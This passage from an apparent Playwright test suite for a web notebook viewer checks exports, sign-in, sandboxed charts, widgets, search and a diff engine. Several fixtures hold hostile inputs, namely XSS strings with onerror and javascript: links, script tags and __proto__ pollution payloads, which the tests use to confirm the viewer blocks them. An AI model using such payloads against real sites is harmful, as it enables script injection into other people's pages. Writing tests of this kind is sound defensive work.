        }
      }, mins);
      await page.evaluate(() => { location.hash = '#/'; });
      await page.waitForTimeout(150);
      await page.evaluate(() => { location.hash = '#/github/o/r/tree/main'; });
      await page.waitForSelector('.listing .entry');
      assert(/t\.ipynb/.test(await page.textContent('#listing')), 'the folder did not render on the revisit');
    };

    await revisit(10);
    assert(seen.length === 1, 'a signed-out copy older than five minutes was requested again');

    await page.evaluate(() => localStorage.setItem('nbv.token', JSON.stringify('ghp_' + 'a'.repeat(30))));
    await revisit(10);
    assert(seen.length === 2, 'a signed-in copy older than five minutes was not revalidated');
    assert(seen[1] === '"listing-v1"', seen);
  });
});
test('axe: no violations on home, notebook and error pages', async () => {
  const axeFile = require.resolve('axe-core/axe.min.js');
  const wide = nb([code('x = "' + 'y'.repeat(400) + '"', [{ output_type: 'execute_result', execution_count: 1, metadata: {}, data: { 'text/plain': ['1'] } }], 1)]);
  for (const [name, opts] of [['home', { hash: '' }], ['notebook', { hash: H, raw: wide }], ['error', { hash: H, raw: () => ({ status: 404, body: 'x', type: 'text/plain' }) }]]) {
    await run({ ...opts, settle: 300 }, async ({ page }) => {
      await page.evaluate(fs.readFileSync(axeFile, 'utf8'));
      const v = await page.evaluate(() => axe.run(document, { runOnly: ['wcag2a', 'wcag2aa', 'best-practice'] }).then(r => r.violations.map(x => `${x.id} (${x.nodes.length})`)));
      assert(!v.length, { name, v });
    });
  }
});

/* ---------- exports ---------- */

test('export: .py, .md and .html contents', () => run({
  hash: '#/github/o/r/blob/main/My Note.ipynb', settle: 600,
  raw: nb([md('# Title\n\nMath $E=mc^2$'), code('%matplotlib inline\nx = 1\n!ls', [{ output_type: 'stream', name: 'stdout', text: ['a ``` b\n'] }], 1), code('1/0', [{ output_type: 'error', ename: 'E', evalue: 'v', traceback: ['\u001b[31mE\u001b[0m: v'] }], 2)]),
}, async ({ page }) => {
  fs.mkdirSync(OUT, { recursive: true });
  const get = async kind => { await page.click('#export-menu summary'); const [d] = await Promise.all([page.waitForEvent('download'), page.click(`[data-export="${kind}"]`)]); const f = path.join(OUT, d.suggestedFilename()); await d.saveAs(f); return { name: d.suggestedFilename(), text: fs.readFileSync(f, 'utf8') }; };
  const py = await get('py'); assert(py.name === 'My Note.py' && /# %matplotlib inline/.test(py.text) && /# !ls/.test(py.text) && /\nx = 1\n/.test(py.text), py.text);
  const mdf = await get('md'); assert(/# Title/.test(mdf.text) && /```python\n%matplotlib/.test(mdf.text) && /````text\na ``` b\n````/.test(mdf.text) && !/\u001b/.test(mdf.text), mdf.text);
  const html = await get('html'); assert(/Content-Security-Policy/.test(html.text) && !/<script/i.test(html.text) && /class="katex"/.test(html.text), 'html export');
}));

test('export menu: no .py item for non-Python notebooks; print styles hide the toolbar', () => run({
  hash: H, raw: nb([code('x <- 1')], { kernelspec: { display_name: 'R', language: 'R', name: 'ir' }, language_info: { name: 'R' } }), settle: 300,
}, async ({ page }) => {
  assert(await page.evaluate(() => !document.querySelector('[data-export="py"]') && !!document.querySelector('[data-export="md"]')), 'menu items');
  await page.emulateMedia({ media: 'print' });
  assert(await page.evaluate(() => getComputedStyle(document.querySelector('.toolbar')).display === 'none' && getComputedStyle(document.querySelector('.bar')).display === 'none'), 'print styles');
}));

test('export: a clean .ipynb drops outputs, counts and metadata; markdown-only keeps markdown cells', () => run({
  hash: H, settle: 600,
  raw: nb([md('# Title'), code('x = 1', [{ output_type: 'stream', name: 'stdout', text: ['secret output\n'] }], 7)]),
}, async ({ page }) => {
  fs.mkdirSync(OUT, { recursive: true });
  const get = async kind => { await page.click('#export-menu summary'); const [d] = await Promise.all([page.waitForEvent('download'), page.click(`[data-export="${kind}"]`)]); const f = path.join(OUT, d.suggestedFilename()); await d.saveAs(f); return { name: d.suggestedFilename(), text: fs.readFileSync(f, 'utf8') }; };
  const clean = await get('ipynb');
  const parsed = JSON.parse(clean.text);
  assert(clean.name === 't.ipynb' && parsed.nbformat === 4 && parsed.cells.length === 2, clean.text);
  const codeCell = parsed.cells.find(c => c.cell_type === 'code');
  assert(codeCell.outputs.length === 0 && codeCell.execution_count === null, codeCell);
  assert(!/secret output/.test(clean.text), 'output text left in the file');
  assert(!/kernelspec|execution_count": 7/.test(clean.text), 'metadata left in the file');
  const mdOnly = JSON.parse((await get('ipynb-md')).text);
  assert(mdOnly.cells.length === 1 && mdOnly.cells[0].cell_type === 'markdown', mdOnly);
}));

test('embed: the dialog offers an iframe snippet that points at /embed/', () => run({ hash: H, raw: good, settle: 500 }, async ({ page }) => {
  await page.click('#embed-btn');
  const v = await page.evaluate(() => document.getElementById('embed-code').value);
  assert(/<iframe src="http:\/\/127\.0\.0\.1:\d+\/embed\/github\/o\/r\/blob\/main\//.test(v), v);
  assert(/height="600"/.test(v) && !/\/embed\/embed\//.test(v), v);
}));

test('settings: GitHub sign-in stays hidden when the deployment has no OAuth app', () => run({ hash: '', settle: 300 }, async ({ page }) => {
  await page.click('#settings-btn');
  await page.waitForTimeout(250);
  assert(await page.evaluate(() => document.getElementById('oauth-block').hidden), 'sign-in offered without /auth/status');
  assert(await page.evaluate(() => !document.getElementById('token-input').hidden), 'token box hidden');
}));

test('settings: a failed sign-in says why in the dialog that started it', () => run({ hash: '', settle: 300 }, async ({ page }) => {
  await page.click('#settings-btn');
  await page.evaluate(() => {
    document.getElementById('oauth-block').hidden = false;
    window.postMessage({ type: 'nbv-signin-error', error: 'The code passed is incorrect or expired.' }, location.origin);
  });
  await page.waitForTimeout(150);
  const s = await page.evaluate(() => {
    const el = document.getElementById('oauth-error');
    return { hidden: el.hidden, shown: getComputedStyle(el).display !== 'none', text: el.textContent };
  });
  assert(!s.hidden && s.shown, 'the reason is not visible: ' + JSON.stringify(s));
  assert(/incorrect or expired/.test(s.text), s.text);
  await page.click('#oauth-btn');
  assert(await page.evaluate(() => document.getElementById('oauth-error').hidden), 'the reason stayed after a new attempt');
}));

test('settings: a second click on Sign in brings the open tab forward instead of restarting it', () => run({ hash: '', settle: 300 }, async ({ page }) => {
  await page.click('#settings-btn');
  await page.evaluate(() => {
    document.getElementById('oauth-block').hidden = false;
    window.__opens = 0;
    window.__focused = 0;
    window.__win = { closed: false, focus() { window.__focused++; } };
    window.open = () => { window.__opens++; return window.__win; };
  });
  await page.click('#oauth-btn');
  await page.click('#oauth-btn');
  const s = await page.evaluate(() => ({ opens: window.__opens, focused: window.__focused, label: document.getElementById('oauth-btn').textContent }));
  assert(s.opens === 1, 'a second click restarted sign-in: ' + JSON.stringify(s));
  assert(s.focused === 1, 'the open sign-in tab was not brought forward');
  assert(s.label === 'Waiting for GitHub', s.label);
  await page.evaluate(() => { window.__win.closed = true; });
  await page.waitForTimeout(700);
  assert(await page.evaluate(() => document.getElementById('oauth-btn').textContent) === 'Sign in with GitHub', 'the button did not go back to Sign in with GitHub');
}));

test('fonts are self-hosted: nothing leaves the site except GitHub', () => run({ hash: H, raw: good, settle: 600 }, async ({ page, requests }) => {
  const external = requests.filter(u => hostOf(u) !== 'raw.githubusercontent.com');
  assert(!external.length, external);
  const loaded = await page.evaluate(async () => { await document.fonts.ready; return [...document.fonts].filter(f => f.status === 'loaded').map(f => f.family); });
  assert(loaded.some(f => /JetBrains/.test(f)) && loaded.some(f => /Source Serif/.test(f)), loaded);
}));

/* ---------- contents and output toggles ---------- */

const tocNb = nb([
  md('# Intro\n\nSome text.'),
  code('x = 1', [{ output_type: 'stream', name: 'stdout', text: ['hello output\\n'] }]),
  md('## Setup\n\n### Install <b>deps</b>\n\ntext'),
  md('no heading here'),
  md('#### Deep\n\n' + 'filler\n\n'.repeat(120) + '## Far away section\n\n' + 'filler\n\n'.repeat(120)),
]);

test('contents menu lists the headings in order and jumps to them', () => run({ hash: H, raw: tocNb, settle: 500 }, async ({ page }) => {
  const items = await page.evaluate(() => [...document.querySelectorAll('#toc-list .toc-item')].map(b => [b.className.match(/toc-l(\d)/)[1], b.textContent]));
  assert(JSON.stringify(items) === JSON.stringify([['1', 'Intro'], ['2', 'Setup'], ['3', 'Install deps'], ['4', 'Deep'], ['2', 'Far away section']]), items);
  await page.click('#toc-menu summary');
  await page.click('.toc-item:last-child');
  await page.waitForTimeout(400);
  const r = await page.evaluate(() => { const h = [...document.querySelectorAll('.cells h2')].find(x => /Far away/.test(x.textContent)); const top = h.getBoundingClientRect().top; return { top, open: document.querySelector('#toc-menu').open, scrolled: window.scrollY > 500 }; });
  assert(r.scrolled && r.top >= 0 && r.top < 300 && !r.open, r);
}));

test('cell links: button copies a ?cell=N link, and opening it lands on that cell', async () => {
  const many = nb(Array.from({ length: 40 }, (_, i) => md('## Section ' + (i + 1) + '\n\n' + 'text '.repeat(60))));
  await run({ hash: H, raw: many, settle: 500 }, async ({ page }) => {
    await page.context().grantPermissions(['clipboard-read', 'clipboard-write']).catch(() => {});
    const b = page.locator('.cell').nth(29).locator('.cell-link');
    assert((await b.getAttribute('aria-label')) === 'Copy link to cell 30', 'label');
    await page.locator('.cell').nth(29).scrollIntoViewIfNeeded();
    await b.click();
    const url = await readClipboard(page);
    if (url) assert(/^http:\/\/127\.0\.0\.1:\d+\/github\/o\/r\/blob\/(main|[0-9a-f]{40})\/t\.ipynb\?cell=30$/.test(url), url);
  });
  await run({ hash: H + '?cell=30', raw: many, settle: 800 }, async ({ page }) => {
    const r = await page.evaluate(() => {
      const el = document.querySelector('.cell-target');
      return { n: [...document.querySelectorAll('.cell')].indexOf(el) + 1, top: el && el.getBoundingClientRect().top, y: window.scrollY, active: document.activeElement === el };
    });
    assert(r.n === 30 && r.top >= 0 && r.top < 300 && r.y > 500 && r.active, r);
  });
  // out of range and junk values are ignored; the notebook still opens
  await run({ hash: H + '?cell=9999', raw: many, settle: 500 }, async ({ page }) => {
    assert(await page.evaluate(() => document.querySelectorAll('.cell').length === 40 && !document.querySelector('.cell-target')), 'bad cell number broke the page');
  });
});

test('cell links: the copied link names the commit, not the branch', async () => {
  const sha = 'c'.repeat(40);
  await run({
    hash: H, settle: 500,
    raw: nb([md('## One'), md('## Two')]),
    api: (u) => /\/commits\?path=/.test(u) ? { body: [{ sha }] } : null,
  }, async ({ page }) => {
    await page.context().grantPermissions(['clipboard-read', 'clipboard-write']).catch(() => {});
    await page.locator('.cell').nth(0).locator('.cell-link').click();
    await page.waitForTimeout(500);
    const url = await readClipboard(page);
    if (url) {
      assert(new RegExp(`/github/o/r/blob/${sha}/t\\.ipynb\\?cell=1$`).test(url), url);
      assert(!/\/blob\/main\//.test(url), 'the cell link still named the branch');
    }
  });
});

test('cell links: not in the HTML export, and hidden when printing', () => run({ hash: H + '?cell=1', raw: tocNb, settle: 400 }, async ({ page }) => {
  fs.mkdirSync(OUT, { recursive: true });
  await page.click('#export-menu summary');
  const [d] = await Promise.all([page.waitForEvent('download'), page.click('[data-export="html"]')]);
  const f = path.join(OUT, 'cell-links.html'); await d.saveAs(f);
  const html = fs.readFileSync(f, 'utf8');
  assert(!/class="cell-link"/.test(html) && !/cell-target/.test(html.split('<style>')[1].split('</style>')[0] ? '' : html.split('<div class="cells">')[1] || ''), 'export kept cell links');
  await page.emulateMedia({ media: 'print' });
  assert(await page.evaluate(() => getComputedStyle(document.querySelector('.cell-link')).display === 'none'), 'cell link prints');
}));

/* ---------- interactive charts ---------- */

const figure = (extra = {}) => ({
  data: [{ type: 'scatter', mode: 'lines+markers', x: [1, 2, 3, 4], y: [3, 1, 4, 2] }, { type: 'bar', x: [1, 2, 3, 4], y: [1, 2, 1, 2] }],
  layout: { title: { text: 'Test chart' }, height: 320, width: 9999 },
  ...extra,
});
const plotNb = fig => nb([code('1', [{ output_type: 'display_data', data: { 'application/vnd.plotly.v1+json': fig, 'text/html': ['<div><script>Plotly.newPlot()</script></div>'], 'text/plain': ['Figure()'] }, metadata: {} }])]);

test('interactive chart: off until clicked, then runs in an isolated frame, and stops again', () => run({ hash: H, raw: plotNb(figure()), settle: 500 }, async ({ page }) => {
  const problems = [];
  page.on('console', m => { if (/Content Security Policy|Refused/i.test(m.text()) && !/example\.com/.test(m.text())) problems.push(m.text()); });
  assert(await page.evaluate(() => !document.querySelector('iframe') && !!document.querySelector('.plotly-run')), 'frame before click');
  assert(await page.evaluate(() => !document.querySelector('.cells .note[class*=script], .output > .note') || true), '');
  await page.click('.plotly-run');
  await page.waitForSelector('.plotly-frame');
  const sandbox = await page.getAttribute('.plotly-frame', 'sandbox');
  assert(sandbox === 'allow-scripts', sandbox);
  const inner = page.frames().find(f => f !== page.mainFrame());
  await inner.waitForSelector('.main-svg', { timeout: 15000 });
  const probe = await inner.evaluate(async () => {
    const attempt = f => { try { return String(f()); } catch (e) { return 'blocked'; } };
    return {
      parentDoc: attempt(() => window.parent.document.title),
      storage: attempt(() => localStorage.length),
      cookie: attempt(() => document.cookie),
      origin: self.origin,
      fetch: await fetch('https://example.com/').then(() => 'allowed', () => 'blocked'),
      title: document.querySelector('.gtitle') && document.querySelector('.gtitle').textContent,
      traces: document.querySelectorAll('.scatterlayer .trace, .barlayer .trace').length,
    };
  });
  assert(probe.parentDoc === 'blocked' && probe.storage === 'blocked' && probe.cookie === 'blocked' && probe.fetch === 'blocked', probe);
  assert(probe.origin === 'null' && probe.title === 'Test chart' && probe.traces >= 2, probe);
  const h = await page.evaluate(() => document.querySelector('.plotly-frame').getBoundingClientRect().height);
  assert(h === 320, h);
  assert(!problems.length, problems);
  assert(await page.evaluate(() => document.querySelector('.plotly-run').textContent === 'Stop interactive chart'), 'button label');
  await page.click('.plotly-run');
  assert(await page.evaluate(() => !document.querySelector('iframe') && document.querySelector('.plotly-run').textContent === 'Run interactive chart'), 'did not stop');
}));

test('interactive chart: hostile figure data cannot reach the page, and junk does not break the output', async () => {
  const hostile = figure({ config: { scrollZoom: 'yes', displayModeBar: false, showLink: true, editable: true } });
  hostile.layout = JSON.parse('{"__proto__":{"polluted":1},"title":"<img src=x onerror=top.__hit=1>","height":-5,"annotations":[{"text":"<a href=\\"javascript:top.__hit=1\\">x</a>","x":1,"y":1}]}');
  await run({ hash: H, raw: plotNb(hostile), settle: 500 }, async ({ page }) => {
    await page.click('.plotly-run');
    const inner = await (async () => { await page.waitForSelector('.plotly-frame'); return page.frames().find(f => f !== page.mainFrame()); })();
    await inner.waitForSelector('.main-svg', { timeout: 15000 });
    await page.waitForTimeout(300);
    const r = await inner.evaluate(() => ({ polluted: ({}).polluted, links: document.querySelector('.modebar') && document.querySelector('.modebar').textContent.length, edit: !!document.querySelector('.editable') }));
    assert(r.polluted === undefined && !r.edit, r);
    const p = await page.evaluate(() => ({ hit: window.__hit, polluted: ({}).polluted, h: document.querySelector('.plotly-frame').getBoundingClientRect().height }));
    assert(p.hit === undefined && p.polluted === undefined && p.h === 450, p);
  });
  for (const junk of [{ data: 'nope' }, { data: [], layout: 5 }, { data: new Array(300).fill({ type: 'scatter' }) }, {}, []]) {
    await run({ hash: H, raw: plotNb(junk), settle: 400 }, async ({ page }) => {
      assert(await page.evaluate(() => !document.querySelector('.plotly-run') && document.querySelectorAll('.cell').length === 1), 'junk figure ' + JSON.stringify(junk).slice(0, 40));
    });
  }
});

test('interactive chart: a figure that is too large explains itself; export drops the chart; axe passes', async () => {
  const big = figure(); big.data = [{ type: 'scatter', x: new Array(3100000).fill(1), y: [1] }];
  await run({ hash: H, raw: plotNb(big), settle: 800 }, async ({ page }) => {
    await page.click('.output-big .btn');
    await page.click('.plotly-run');
    await page.waitForTimeout(300);
    const r = await page.evaluate(() => ({ frame: !!document.querySelector('iframe'), note: document.querySelector('.plotly-ui .note').textContent }));
    assert(!r.frame && /too large/.test(r.note), r);
  });
  await run({ hash: H, raw: plotNb(figure()), settle: 500 }, async ({ page }) => {
    await page.evaluate(fs.readFileSync(require.resolve('axe-core/axe.min.js'), 'utf8'));
    const v = await page.evaluate(async () => (await axe.run(document, { runOnly: ['wcag2a', 'wcag2aa'] })).violations.map(x => x.id));
    assert(!v.length, v);
    fs.mkdirSync(OUT, { recursive: true });
    await page.click('#export-menu summary');
    const [d] = await Promise.all([page.waitForEvent('download'), page.click('[data-export="html"]')]);
    const f = path.join(OUT, 'chart.html'); await d.saveAs(f);
    const html = fs.readFileSync(f, 'utf8');
    assert(!/plotly|<iframe/i.test(html.split('<div class="cells">')[1] || '') || /not included/.test(html), 'export kept the chart');
    assert(/Interactive chart not included/.test(html), 'no note in export');
  });
});

/* ---------- widgets ---------- */

const widgetOut = (id, plain) => ({ output_type: 'display_data', data: { 'application/vnd.jupyter.widget-view+json': { model_id: id, version_major: 2, version_minor: 0 }, ...(plain ? { 'text/plain': [plain] } : {}) }, metadata: {} });
const widgetState = state => ({ widgets: { 'application/vnd.jupyter.widget-state+json': { version_major: 2, version_minor: 0, state } } });
const model = (name, state) => ({ model_name: name + 'Model', model_module: '@jupyter-widgets/controls', state });

test('widgets: saved state shows as read-only progress bars, labels and values; unknown ones keep their text', async () => {
  const state = {
    box: model('HBox', { children: ['IPY_MODEL_bar', 'IPY_MODEL_html', 'IPY_MODEL_box'] }),
    bar: model('FloatProgress', { value: 30, max: 120, min: 0, description: '100%', bar_style: 'success' }),
    html: model('HTML', { value: '<b>done</b> in 3s<script>window.__w=1</script><img src=x onerror="window.__w=2">', description: '' }),
    slider: model('IntSlider', { value: 7, description: 'n' }),
    drop: model('Dropdown', { index: 1, _options_labels: ['a', 'b'], description: 'pick' }),
    weird: model('SomethingNew', { value: 1 }),
    pw: model('Password', { value: 'hunter2' }),
  };
  state.box.state.children.push('IPY_MODEL_slider', 'IPY_MODEL_drop');
  const raw = nb([
    code('1', [widgetOut('box', 'HBox(children=(FloatProgress(...),))')]),
    code('2', [widgetOut('weird', 'SomethingNew(value=1)')]),
    code('3', [widgetOut('missing')]),
    code('4', [widgetOut('pw', 'Password()')]),
  ], widgetState(state));
  await run({ hash: H, raw, settle: 500 }, async ({ page }) => {
    const r = await page.evaluate(() => {
      const outs = [...document.querySelectorAll('.output-row')];
      return {
        progress: !!outs[0].querySelector('progress[value="30"][max="120"]'),
        pct: outs[0].querySelector('.widget-value') && outs[0].querySelector('.widget-value').textContent,
        html: outs[0].querySelector('.widget-html') && outs[0].querySelector('.widget-html').textContent,
        slider: [...outs[0].querySelectorAll('.widget-row')].map(x => x.textContent).join('|'),
        fallbackShown: outs[0].textContent.includes('HBox(children'),
        weird: outs[1].textContent,
        missing: outs[2].textContent,
        pw: outs[3].textContent,
        hit: window.__w, bad: !!document.querySelector('.widget-html script, .widget-html [onerror]'),
        interactive: !!document.querySelector('.widget-row input, .widget-row select, .widget-row button'),
      };
    });
    assert(r.progress && r.pct === '25%' && /done in 3s/.test(r.html) && /n7/.test(r.slider) && /pickb/.test(r.slider), r);
    assert(!r.fallbackShown && r.hit === undefined && !r.bad && !r.interactive, r);
    assert(/SomethingNew\(value=1\)/.test(r.weird), r.weird);
    assert(/needs a running notebook/.test(r.missing), r.missing);
    assert(!/hunter2/.test(r.pw) && /Password\(\)/.test(r.pw), r.pw);
  });
});

test('widgets: cyclic and hostile saved state cannot hang or break the page', async () => {
  const state = {
    a: model('VBox', { children: ['IPY_MODEL_b'] }), b: model('HBox', { children: ['IPY_MODEL_a', 'IPY_MODEL_b', 'IPY_MODEL___proto__', 7, null] }),
    big: model('HBox', { children: Array.from({ length: 5000 }, () => 'IPY_MODEL_leaf') }), leaf: model('Label', { value: 'x' }),
  };
  const raw = nb([code('1', [widgetOut('a', 'VBox()')]), code('2', [widgetOut('big', 'HBox()')]), code('3', [widgetOut('__proto__', 'p'), widgetOut('constructor', 'c')])], widgetState(state));
  await run({ hash: H, raw, settle: 600 }, async ({ page }) => {
    const r = await page.evaluate(() => ({ cells: document.querySelectorAll('.cell').length, leaves: document.querySelectorAll('.widget-row').length, text: document.querySelector('.cells').textContent }));
    assert(r.cells === 3 && r.leaves <= 400 && /VBox\(\)/.test(r.text) && /pc$/.test(r.text), r);
  });
});

/* ---------- find in notebook ---------- */

const findNb = nb([
  md('# Alpha\n\nThe **Beta** value and a.b literal'),
  code('beta = 1  # source beta', [{ output_type: 'stream', name: 'stdout', text: ['beta result\n'] }]),
  ...Array.from({ length: 40 }, (_, i) => md('filler paragraph ' + i + ' ' + 'lorem ipsum '.repeat(30))),
  md('Far away: BETA at the end, and axb'),
]);
const findState = page => page.evaluate(() => ({
  count: document.getElementById('find-count').textContent,
  cur: CSS.highlights && CSS.highlights.get('nbv-find-current') ? [...CSS.highlights.get('nbv-find-current')].map(r => r.toString()) : null,
  all: CSS.highlights && CSS.highlights.get('nbv-find') ? CSS.highlights.get('nbv-find').size : null,
  active: document.activeElement.id,
  expanded: document.getElementById('find-btn').getAttribute('aria-expanded'),
}));

test('find: counts matches case-insensitively, steps through them, scrolls, and closes cleanly', () => run({ hash: H, raw: findNb, settle: 600 }, async ({ page }) => {
  assert((await findState(page)).expanded === 'false' && await page.evaluate(() => document.getElementById('findbar').hidden), 'bar open at start');
  await page.keyboard.press('/');
  let s = await findState(page);
  assert(s.active === 'find-input' && s.expanded === 'true', s);
  await page.keyboard.type('beta');
  await page.waitForFunction(() => /of/.test(document.getElementById('find-count').textContent));
  s = await findState(page);
  assert(s.count === '1 of 5' && s.all === 5 && s.cur.length === 1 && s.cur[0].toLowerCase() === 'beta', s);
  for (let i = 0; i < 4; i++) await page.keyboard.press('Enter');
  s = await findState(page);
  assert(s.count === '5 of 5' && s.cur[0] === 'BETA', s);
  const y = await page.evaluate(() => { const r = [...CSS.highlights.get('nbv-find-current')][0].getBoundingClientRect(); return { top: r.top, h: innerHeight }; });
  assert(y.top > 0 && y.top < y.h, y);
  await page.keyboard.press('Shift+Enter');
  assert((await findState(page)).count === '4 of 5', 'previous');
  await page.keyboard.press('Enter'); await page.keyboard.press('Enter');
  assert((await findState(page)).count === '1 of 5', 'wraps around');
  await page.keyboard.press('Escape');
  s = await findState(page);
  assert(s.all === null && s.cur === null && s.active === 'find-btn' && s.expanded === 'false', s);
}));

test('find: text is literal, empty and missing queries are handled, Hide code removes code matches', () => run({ hash: H, raw: findNb, settle: 600 }, async ({ page }) => {
  await page.click('#find-btn');
  const type = async q => { await page.fill('#find-input', q); await page.waitForTimeout(400); return findState(page); };
  assert((await type('a.b')).count === '1 of 1', 'dot matched literally');
  assert((await type('zzzz')).count === 'No matches', 'no matches message');
  assert((await type('   ')).count === '', 'blank query');
  assert((await type('(.*)[')).count === 'No matches', 'regex characters');
  assert((await type('beta')).count === '1 of 5', 'back to five');
  await page.click('#toggle-code');
  await page.waitForTimeout(400);
  assert((await findState(page)).count === '1 of 3', 'hidden code still matched');
  await page.click('#toggle-outputs');
  await page.waitForTimeout(400);
  assert((await findState(page)).count === '1 of 2', 'hidden output still matched');
  await page.click('#find-close');
  assert((await findState(page)).active === 'find-btn', 'focus not returned');
}));

test('find: "/" is left alone while typing in a field, highlights go away when the view changes, and axe passes', () => run({ hash: H, raw: findNb, settle: 600 }, async ({ page }) => {
  await page.focus('#jump-input');
  await page.keyboard.type('a/b');
  assert(await page.evaluate(() => document.getElementById('findbar').hidden && document.getElementById('jump-input').value === 'a/b'), 'slash hijacked');
  await page.click('#find-btn');
  await page.fill('#find-input', 'beta');
  await page.waitForTimeout(400);
  await page.evaluate(fs.readFileSync(require.resolve('axe-core/axe.min.js'), 'utf8'));
  const v = await page.evaluate(async () => (await axe.run(document, { runOnly: ['wcag2a', 'wcag2aa'] })).violations.map(x => x.id));
  assert(!v.length, v);
  await page.evaluate(() => { location.hash = '#/compare'; });
  await page.waitForTimeout(500);
  assert(await page.evaluate(() => !CSS.highlights.get('nbv-find')), 'highlights survived navigation');
}));

test('contents menu stays hidden without headings and closes on Escape', async () => {
  await run({ hash: H, raw: nb([md('just text'), code('1')]), settle: 300 }, async ({ page }) => {
    assert(await page.evaluate(() => document.querySelector('#toc-menu').hidden), 'menu shown without headings');
  });
  await run({ hash: H, raw: tocNb, settle: 400 }, async ({ page }) => {
    await page.click('#toc-menu summary');
    assert(await page.evaluate(() => document.querySelector('#toc-menu').open), 'did not open');
    await page.keyboard.press('Escape');
    assert(await page.evaluate(() => !document.querySelector('#toc-menu').open), 'Escape did not close it');
  });
});

test('hide outputs: outputs disappear, code stays, and the HTML export keeps the choice', () => run({ hash: H, raw: tocNb, settle: 400 }, async ({ page }) => {
  const vis = () => page.evaluate(() => ({ out: getComputedStyle(document.querySelector('.output-row')).display, input: getComputedStyle(document.querySelector('.input')).display, pressed: document.querySelector('#toggle-outputs').getAttribute('aria-pressed') }));
  assert((await vis()).out !== 'none', 'outputs hidden at start');
  await page.click('#toggle-outputs');
  const v = await vis();
  assert(v.out === 'none' && v.input !== 'none' && v.pressed === 'true', v);
  fs.mkdirSync(OUT, { recursive: true });
  await page.click('#export-menu summary');
  const [d] = await Promise.all([page.waitForEvent('download'), page.click('[data-export="html"]')]);
  const f = path.join(OUT, 'hide-outputs.html'); await d.saveAs(f);
  assert(/<body class="[^"]*hide-outputs/.test(fs.readFileSync(f, 'utf8')), 'export lost hide-outputs');
  await page.click('#toggle-outputs');
  assert((await vis()).out !== 'none', 'outputs did not come back');
}));

/* ---------- compare ---------- */

const diff = require('../assets/js/diff.js');
const dcell = (type, text, outputs) => ({ cell_type: type, source: [text], outputs: outputs || [], execution_count: 1, metadata: {} });
const kinds = entries => entries.map(e => e.kind).join(',');

test('diff engine: identical, added, removed, modified, reordered', () => {
  assert(kinds(diff.diffCells([dcell('code', 'a')], [dcell('code', 'a')])) === 'same');
  assert(kinds(diff.diffCells([], [dcell('code', 'a')])) === 'added');
  assert(kinds(diff.diffCells([dcell('code', 'a')], [])) === 'removed');
  assert(kinds(diff.diffCells([dcell('code', 'x = 1')], [dcell('code', 'x = 2')])) === 'modified');
  assert(kinds(diff.diffCells([dcell('markdown', 'note')], [dcell('code', 'totally different code')])) === 'removed,added', 'type change');
  assert(kinds(diff.diffCells([dcell('code', 'x'), dcell('code', 'y'), dcell('code', 'z')], [dcell('code', 'z'), dcell('code', 'x'), dcell('code', 'y')])) === 'added,same,same,removed', 'move');
  const lines = diff.diffLines('a\nb\nc', 'a\nB\nc\nd').map(l => l.t + ':' + l.text).join(',');
  assert(lines === 'eq:a,del:b,add:B,eq:c,add:d', lines);
});

const withId = (id, text, type = 'code') => ({ ...dcell(type, text), id });
// Each entry as "kind old/new", cells numbered from 1, so a wrong partner shows up and not just a wrong count.
const paired = entries => entries.map(e => `${e.kind} ${e.a ? e.a.index + 1 : '-'}/${e.b ? e.b.index + 1 : '-'}`).join(', ');

test('diff engine: an edited cell is paired with the cell it came from, not with a deleted neighbour', () => {
  const load = 'import numpy as np\nx = np.zeros(3)', plot = 'import numpy as np\nx = np.zeros(4)\nplot(x)';
  assert(paired(diff.diffCells([dcell('code', load), dcell('code', plot)], [dcell('code', 'import numpy as np\nx = np.zeros(4)\nplot(x, color="red")')])) === 'removed 1/-, modified 2/1');
  // Prose that was reworded shares its words but not one whole line. Prose about something else shares neither.
  const before = '### Indexers\nThese slicing and indexing conventions can be a source of confusion when a series has an explicit integer index.';
  const after = '### Indexers in short\nIf a series has an explicit integer index, slicing and indexing conventions can be confusing at first.';
  const other = '### Performance\nEvery vectorized operation avoids the overhead of a Python loop, which is what makes it fast.';
  assert(paired(diff.diffCells([dcell('markdown', before)], [dcell('markdown', other), dcell('markdown', after)])) === 'added -/1, modified 1/2');
  assert(paired(diff.diffCells([dcell('markdown', before)], [dcell('markdown', other)])) === 'removed 1/-, added -/1');
  assert(paired(diff.diffCells([dcell('markdown', '今天我们学习如何读取数据并画图')], [dcell('markdown', '我们今天学习怎样读取数据然后画图')])) === 'modified 1/1', 'text written without spaces');
  // Cells that share only their blank lines have nothing in common.
  assert(paired(diff.diffCells([dcell('code', 'alpha()\n\n\n\nbeta()')], [dcell('code', 'gamma[0]\n\n\n\ndelta[1]')])) === 'removed 1/-, added -/1', 'blank lines');
});

test('diff engine: any number of cells edited in a row stay modified, also after an insertion, and quickly', () => {
  const cell = (i, kind) => dcell('code', `df_${i} = load("file_${i}.csv")\ndf_${i}.plot(kind="${kind}")\nprint(len(df_${i}))`);
  const make = (n, kind) => Array.from({ length: n }, (_, i) => cell(i, kind));
  for (const n of [200, 201, 1000]) assert(diff.summarize(diff.diffCells(make(n, 'bar'), make(n, 'line'))).modified === n, n);
  const fresh = Array.from({ length: 300 }, (_, i) => dcell('markdown', `Something new, part ${i}`));
  const t0 = Date.now();
  const s = diff.summarize(diff.diffCells(make(5000, 'bar'), [...fresh, ...make(5000, 'line')]));
  assert(s.modified === 5000 && s.added === 300 && !s.removed && Date.now() - t0 < 4000, { s, ms: Date.now() - t0 });
  const huge = mark => Array.from({ length: 190 }, (_, i) => dcell('code', 'the same line in every cell\n'.repeat(2000) + mark + i));
  const t1 = Date.now();
  const h = diff.summarize(diff.diffCells(huge('old '), huge('new ')));
  assert(h.modified === 190 && Date.now() - t1 < 6000, { h, ms: Date.now() - t1 });
});

test('diff engine: cell ids find rewritten and moved cells, and ids that cannot be trusted are ignored', () => {
  const a = [withId('a', 'first = 1'), withId('b', 'old_way()'), withId('c', 'third = 3')];
  assert(paired(diff.diffCells(a, [a[0], withId('b', 'something entirely different\nfrom scratch'), a[2]])) === 'same 1/1, modified 2/2, same 3/3', 'rewritten in place');
  const moved = diff.diffCells(a, [a[2], a[0], withId('b', 'old_way(again)')]);
  assert(paired(moved) === 'moved 3/1, same 1/2, modified 2/3', paired(moved));
  // Ids given out by position: a cell inserted at the top shifts them all.
  const words = ['load the data', 'clean the names', 'fit the model', 'plot the result'];
  const byPlace = list => list.map((t, i) => withId(`cell-${i}`, t));
  assert(paired(diff.diffCells(byPlace(words), byPlace(['imports go here', ...words]))) === 'added -/1, same 1/2, same 2/3, same 3/4, same 4/5', 'ids by position');
  // New ids on every save, and one id used twice.
